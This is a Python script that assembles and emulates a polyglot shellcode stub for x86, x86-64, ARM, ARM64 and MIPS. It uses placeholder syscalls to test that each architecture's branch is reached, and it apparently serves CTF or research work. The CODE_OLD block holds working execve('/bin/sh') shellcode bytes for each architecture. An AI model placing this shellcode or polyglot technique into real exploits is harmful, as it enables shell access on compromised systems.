#!/usr/bin/env python
from __future__ import print_function
from unicorn import *
from unicorn.x86_const import *
from unicorn.arm_const import *
from unicorn.arm64_const import *
from unicorn.mips_const import *

TIMEOUT=1 * UC_SECOND_SCALE
MAX_INST = 1000000

from capstone import *
from keystone import *

# https://github.com/ixty/xarch_shellcode/blob/master/stage0/poc.asm

# separate assembly instructions by ; or \n

# ', '.join(['%#04x' % ord(x) for x in asm(shellcraft.mips.linux.sh(), arch='mips')])

CODE_OLD = b"""
_start:
db 0xeb, _x86-_start-2, 0x10, 0x32

db (_arm-_start-8-4)/4, 0x00, 0x00, 0x2a
db (_arm64-_start-8)/4, 0x00, 0x00, 0x14

db 0x20, 0x00, 0x00, 0x10
db 0x00, 0x00, 0x00, 0x00

nop;nop;nop;
_x86:
xor eax, eax
db 0x40
nop
jz _x86_64

_x86_32:
    db 0x31, 0xc0, 0x50, 0x68, 0x2f, 0x2f, 0x73, 0x68, 0x68, 0x2f, 0x62, 0x69, 0x6e, 0x89, 0xe3, 0x50, 0x53, 0x89, 0xe1, 0xb0, 0x0b, 0xcd, 0x80

_x86_64:
    db 0x31, 0xc0, 0x48, 0xbb, 0xd1, 0x9d, 0x96, 0x91, 0xd0, 0x8c, 0x97, 0xff, 0x48, 0xf7, 0xdb, 0x53, 0x54, 0x5f, 0x99, 0x52, 0x57, 0x54, 0x5e, 0xb0, 0x3b, 0x0f, 0x05
    
    db 0x00, 0x00, 0x00
_arm:
    db 0x01, 0x30, 0x8f, 0xe2, 0x13, 0xff, 0x2f, 0xe1, 0x78, 0x46, 0x08, 0x30, 0x49, 0x1a, 0x92, 0x1a, 0x0b, 0x27, 0x01, 0xdf, 0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00


_arm64:
    db 0x00, 0x00, 0x00, 0x90, 0xa0, 0x00, 0x00, 0x10, 0x02, 0x00, 0x80, 0xd2, 0x01, 0x00, 0x80, 0xd2, 0xa8, 0x1b, 0x80, 0xd2, 0x01, 0x00, 0x00, 0xd4, 0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00

    db 0x00, 0x00, 0x00, 0x00
_mips:
    db 0x62, 0x69, 0x09, 0x3c, 0x2f, 0x2f, 0x29, 0x35, 0xf4, 0xff, 0xa9, 0xaf, 0x73, 0x68, 0x09, 0x3c, 0x6e, 0x2f, 0x29, 0x35, 0xf8, 0xff, 0xa9, 0xaf, 0xfc, 0xff, 0xa0, 0xaf, 0xf4, 0xff, 0xbd, 0x27, 0x20, 0x20, 0xa0, 0x03, 0xfc, 0xff, 0xa0, 0xaf, 0xfc, 0xff, 0xbd, 0x27, 0xff, 0xff, 0x06, 0x28, 0xfc, 0xff, 0xa6, 0xaf, 0xfc, 0xff, 0xbd, 0x23, 0x20, 0x30, 0xa0, 0x03, 0x73, 0x68, 0x09, 0x34, 0xfc, 0xff, 0xa9, 0xaf, 0xfc, 0xff, 0xbd, 0x27, 0xff, 0xff, 0x05, 0x28, 0xfc, 0xff, 0xa5, 0xaf, 0xfc, 0xff, 0xbd, 0x23, 0xfb, 0xff, 0x19, 0x24, 0x27, 0x28, 0x20, 0x03, 0x20, 0x28, 0xbd, 0x00, 0xfc, 0xff, 0xa5, 0xaf, 0xfc, 0xff, 0xbd, 0x23, 0x20, 0x28, 0xa0, 0x03, 0xab, 0x0f, 0x02, 0x34, 0x0c, 0x01, 0x01, 0x01
""".strip()

CODE = b"""
_start:
    db 0xeb, _x86-_start-2, 0x10, 0x32

    db (_arm-_start-8-4)/4, 0x00, 0x00, 0x2a
    db (_arm64-_start-8)/4, 0x00, 0x00, 0x14

    db (_mips-_start-10)/4, 0x00, 0x00, 0x10
    db 0x00, 0x00, 0x00, 0x00, 0x00, 0x00

_x86:
    xor eax, eax
    db 0x40
    nop
    jz _x86_64
    

_x86_32:
    db %s

_x86_64:
    db %s

_arm:
    db %s

_arm64:
    db %s

_mips:
    db %s
""".strip()

# TODO
PAYLOAD_X86 = """
_start:
call _step2
_step2:
pop ecx
add ecx, 16
mov eax, %#x
mov ebx, %#x
int 0x80
_string1: .asciz "%s"
""".strip()

#TODO
PAYLOAD_X64 = """
_start:
call _step2
_step2:
pop rsi
add rsi, 20
mov rax, %#x
mov rdi, %#x
syscall
_string1: .asciz "%s"
""".strip()

#TODO
PAYLOAD_ARM = """
_start:
bl _step2
_step2:
mov r1, lr
add r1, r1, 20
mov r7, %#x
mov r0, %#x
svc 0
_string1: .asciz "%s"
""".strip()

#TODO
PAYLOAD_ARM64 = """
_start:
bl _step2
_step2:
mov x1, lr
add x1, x1, 20
mov x8, %#x
mov x0, %#x
svc 0
_string1: .asciz "%s"
"""

#TODO
PAYLOAD_MIPS = """
_start:
bltzal $a2, _step2
nop
_step2:
move $a1, $ra
add $a1, $a1, 24
li $v0, %#x
li $a0, %#x
syscall
_string1: .asciz "%s"
"""

def asm(code, arch, mode, nasm=False):
    try:
        ks = Ks(arch, mode)
        if nasm:
            ks.syntax = KS_OPT_SYNTAX_NASM
        encoding, count = ks.asm(code)
        print("%s = %s (number of statements: %u)" %(code, encoding, count))
        return ''.join(chr(x) for x in encoding)
    except KsError as e:
        print("ERROR: %s" %e)
        print(e.get_asm_count())
        print(e.stat_count)
        return False

def pad(encoded):
    return ', '.join(['%#04x' % ord(x) for x in encoded.ljust(128, '\x00')])

p1 = PAYLOAD_X86 % (0xdead, 0xbeef, "secrets")
print(p1)
p1 = pad(asm(p1, KS_ARCH_X86, KS_MODE_32))

p2 = PAYLOAD_X64 % (0xdead, 0xbeef, "secrets")
print(p2)
p2 = pad(asm(p2, KS_ARCH_X86, KS_MODE_64))


p3 = PAYLOAD_ARM % (0xdead, 0xbeef, "secrets")
print(p3)
p3 = pad(asm(p3, KS_ARCH_ARM, KS_MODE_ARM))


p4 = PAYLOAD_ARM64 % (0xdead, 0xbeef, "secrets")
print(p4)
p4 = pad(asm(p4, KS_ARCH_ARM64, 0))

p5 = PAYLOAD_MIPS % (0xdead, 0xbeef, "secrets")
print(p5)
p5 = pad(asm(p5, KS_ARCH_MIPS, KS_MODE_32 + UC_MODE_LITTLE_ENDIAN))


code = CODE % (p1, p2, p3, p4, p5)
code = code.strip()

print(code)
encoding = asm(code, KS_ARCH_X86, KS_MODE_32, nasm=True)

def disas(code, arch, mode):
    md = Cs(arch, mode)
    md.skipdata = True
    for i in md.disasm(code, 0x1000):
        print("0x%x:\t%s\t\t%s\t%s" %(i.address, ' '.join([hex(x) for x in i.bytes]), i.mnemonic, i.op_str))

print(code)
encoding_old = asm(CODE_OLD, KS_ARCH_X86, KS_MODE_32, nasm=True)
print('='*6 + 'MIPS' + '='*6)
disas(encoding_old, CS_ARCH_MIPS, CS_MODE_32 + CS_MODE_LITTLE_ENDIAN)


#print('='*6 + 'x86-32' + '='*6)
#disas(encoding, CS_ARCH_X86, CS_MODE_32)
#print('='*6 + 'x86-64' + '='*6)
#disas(encoding, CS_ARCH_X86, CS_MODE_64)
#print('='*6 + 'ARM-32' + '='*6)
#disas(encoding, CS_ARCH_ARM, CS_MODE_ARM)
#print('='*6 + 'ARM-64' + '='*6)
#disas(encoding, CS_ARCH_ARM64, CS_MODE_ARM)
print('='*6 + 'MIPS' + '='*6)
disas(encoding, CS_ARCH_MIPS, CS_MODE_32 + CS_MODE_LITTLE_ENDIAN)

# memory address where emulation starts
ADDRESS = 0x1000000

# callback for tracing instructions
def hook_code(uc, address, size, user_data):
    print(">>> Tracing instruction at 0x%x, instruction size = 0x%x" %(address, size))
    # read this instruction code from memory
    tmp = uc.mem_read(address, size)
    print("*** PC = %x *** :" %(address), end="")
    for i in tmp:
        print(" %02x" %i, end="")
    print("")

def hook_block(uc, address, size, user_data):
    print(">>> Tracing basic block at 0x%x, block size = 0x%x" %(address, size))

def read_string(uc, address):
    res = ""
    read_bytes = 0
    while True:
        try:
            c = uc.mem_read(address + read_bytes, 1)[0]
        except UcError:
            return ""
        if c == 0:
            return res
        read_bytes += 1
        res += chr(c)

# callback for tracing Linux interrupt
def hook_intr(uc, intno, user_data):
    if intno != 0x80:
        print("got interrupt %x ???" %intno)
        return

    hook_syscall32(uc, user_data)
    


def hook_mips_intr(uc, intno, user_data):
    if intno != 0x11:
        print("got interrupt %x ???" %intno)
        uc.emu_stop()
        return
    
    eip = uc.reg_read(UC_MIPS_REG_PC)
    syscall_num = uc.reg_read(UC_MIPS_REG_V0)
    arg1 = uc.reg_read(UC_MIPS_REG_A0)
    arg2 = uc.reg_read(UC_MIPS_REG_A1)
    arg2str = read_string(uc, arg2)
    print("Syscall: %d (%x), Arg1: %x, Arg2: %s" % (syscall_num, syscall_num, arg1, arg2str))

    if user_data['target'] == [syscall_num, arg1, arg2str]:
        user_data['success'] = True
        uc.emu_stop()


def hook_arm_intr(uc, intno, user_data):
    if intno != 2:
        print("got interrupt %x ???" %intno)
        uc.emu_stop()
        return
    
    eip = uc.reg_read(UC_ARM_REG_IP)
    syscall_num = uc.reg_read(UC_ARM_REG_R7) & 0xFFFF
    arg1 = uc.reg_read(UC_ARM_REG_R0)
    arg2 = uc.reg_read(UC_ARM_REG_R1)
    arg2str = read_string(uc, arg2)
    print("Syscall: %d (%x), Arg1: %x, Arg2: %s" % (syscall_num, syscall_num, arg1, arg2str))

    if user_data['target'] == [syscall_num, arg1, arg2str]:
        user_data['success'] = True
        uc.emu_stop()

def hook_arm64_intr(uc, intno, user_data):
    if intno != 2:
        print("got interrupt %x ???" %intno)
        uc.emu_stop()
        return
    
    eip = uc.reg_read(UC_ARM_REG_IP)
    syscall_num = uc.reg_read(UC_ARM64_REG_X8) % 0xFFFF
    arg1 = uc.reg_read(UC_ARM64_REG_X0)
    arg2 = uc.reg_read(UC_ARM64_REG_X1)
    arg2str = read_string(uc, arg2)
    print("Syscall: %d (%x), Arg1: %x, Arg2: %s" % (syscall_num, syscall_num, arg1, arg2str))

    if user_data['target'] == [syscall_num, arg1, arg2str]:
        user_data['success'] = True
        uc.emu_stop()

def hook_syscall32(uc, user_data):
    eip = uc.reg_read(UC_X86_REG_EIP)
    syscall_num = uc.reg_read(UC_X86_REG_EAX)
    arg1 = uc.reg_read(UC_X86_REG_EBX)
    arg2 = uc.reg_read(UC_X86_REG_ECX)
    arg2str = read_string(uc, arg2)
    print("Syscall: %d (%x), Arg1: %x, Arg2: %s" % (syscall_num, syscall_num, arg1, arg2str))

    if user_data['target'] == [syscall_num, arg1, arg2str]:
        user_data['success'] = True
        uc.emu_stop()

def hook_syscall64(uc, user_data):
    eip = uc.reg_read(UC_X86_REG_RIP)
    syscall_num = uc.reg_read(UC_X86_REG_RAX)
    arg1 = uc.reg_read(UC_X86_REG_RDI)
    arg2 = uc.reg_read(UC_X86_REG_RSI)
    arg2str = read_string(uc, arg2)
    print("Syscall: %d (%x), Arg1: %x, Arg2: %s" % (syscall_num, syscall_num, arg1, arg2str))

    if user_data['target'] == [syscall_num, arg1, arg2str]:
        user_data['success'] = True
        uc.emu_stop()

    uc.emu_stop()

def test_i386(mode, code, target):
    if mode == UC_MODE_32:
        print("Emulate x86_32 code")
    elif mode == UC_MODE_64:
        print("Emulate x86_64 code")
    
    progress = {
        'target': target,
        'success': False
    }

    uc = Uc(UC_ARCH_X86, mode)
    uc.mem_map(ADDRESS, 2 * 1024 * 1024)
    uc.mem_write(ADDRESS, code)
    uc.reg_write(UC_X86_REG_ESP, ADDRESS + 0x200000)
    #uc.hook_add(UC_HOOK_BLOCK, hook_block)
    #uc.hook_add(UC_HOOK_CODE, hook_code)

    if mode == UC_MODE_32:
        uc.hook_add(UC_HOOK_INTR, hook_intr, progress)
        uc.hook_add(UC_HOOK_INSN, hook_syscall32, progress, 1, 0, UC_X86_INS_SYSCALL)
    elif mode == UC_MODE_64:
        uc.hook_add(UC_HOOK_INSN, hook_syscall64, progress, 1, 0, UC_X86_INS_SYSCALL)

    try:
        uc.emu_start(ADDRESS, ADDRESS + len(code), timeout=TIMEOUT * UC_SECOND_SCALE, count=MAX_INST)
        print(">>> Emulation done")
    except UcError as e:
        print("ERROR: %s" % e)
        return False
    return progress['success']

def test_arm(arch, code, target):
    if arch == UC_ARCH_ARM:
        print("Emulate ARM code")
    elif arch == UC_ARCH_ARM64:
        print("Emulate ARM64 code")

    progress = {
        'target': target,
        'success': False
    }
    
    uc = Uc(arch, UC_MODE_ARM)
    uc.mem_map(ADDRESS, 2 * 1024 * 1024)
    uc.mem_write(ADDRESS, code)
    uc.reg_write(UC_ARM_REG_SP, ADDRESS + 0x200000)
    #uc.hook_add(UC_HOOK_BLOCK, hook_block)
    #uc.hook_add(UC_HOOK_CODE, hook_code)
    if arch == UC_ARCH_ARM:
        uc.hook_add(UC_HOOK_INTR, hook_arm_intr, progress)
    elif arch == UC_ARCH_ARM64:
        uc.hook_add(UC_HOOK_INTR, hook_arm64_intr, progress)
    try:
        uc.emu_start(ADDRESS, ADDRESS + len(code), timeout=TIMEOUT * UC_SECOND_SCALE, count=MAX_INST)
        print(">>> Emulation done")
    except UcError as e:
        print("ERROR: %s" % e)
        return False
    return progress['success']

def test_mips(code, target):
    print("Emulate MIPS code")

    progress = {
        'target': target,
        'success': False
    }

    uc = Uc(UC_ARCH_MIPS, UC_MODE_32 + UC_MODE_LITTLE_ENDIAN)
    uc.mem_map(ADDRESS, 2 * 1024 * 1024)
    uc.mem_write(ADDRESS, code)
    uc.reg_write(UC_MIPS_REG_SP, ADDRESS + 0x200000)
    #uc.hook_add(UC_HOOK_BLOCK, hook_block)
    #uc.hook_add(UC_HOOK_CODE, hook_code)
    uc.hook_add(UC_HOOK_INTR, hook_mips_intr, progress)
    
    try:
        uc.emu_start(ADDRESS, ADDRESS + len(code), timeout=TIMEOUT * UC_SECOND_SCALE, count=MAX_INST)
        print(">>> Emulation done")
    except UcError as e:
        print("ERROR: %s" % e)
        return False
    return progress['success']


test_i386(UC_MODE_32, encoding, [0xdead, 0xbeef, "secrets"])
print("=" * 20)
test_i386(UC_MODE_64, encoding, [0xdead, 0xbeef, "secrets"])
print("=" * 20)
test_arm(UC_ARCH_ARM, encoding, [0xdead, 0xbeef, "secrets"])
print("=" * 20)
test_arm(UC_ARCH_ARM64, encoding, [0xdead, 0xbeef, "secrets"])
print("=" * 20)
test_mips(encoding, [0xdead, 0xbeef, "secrets"])
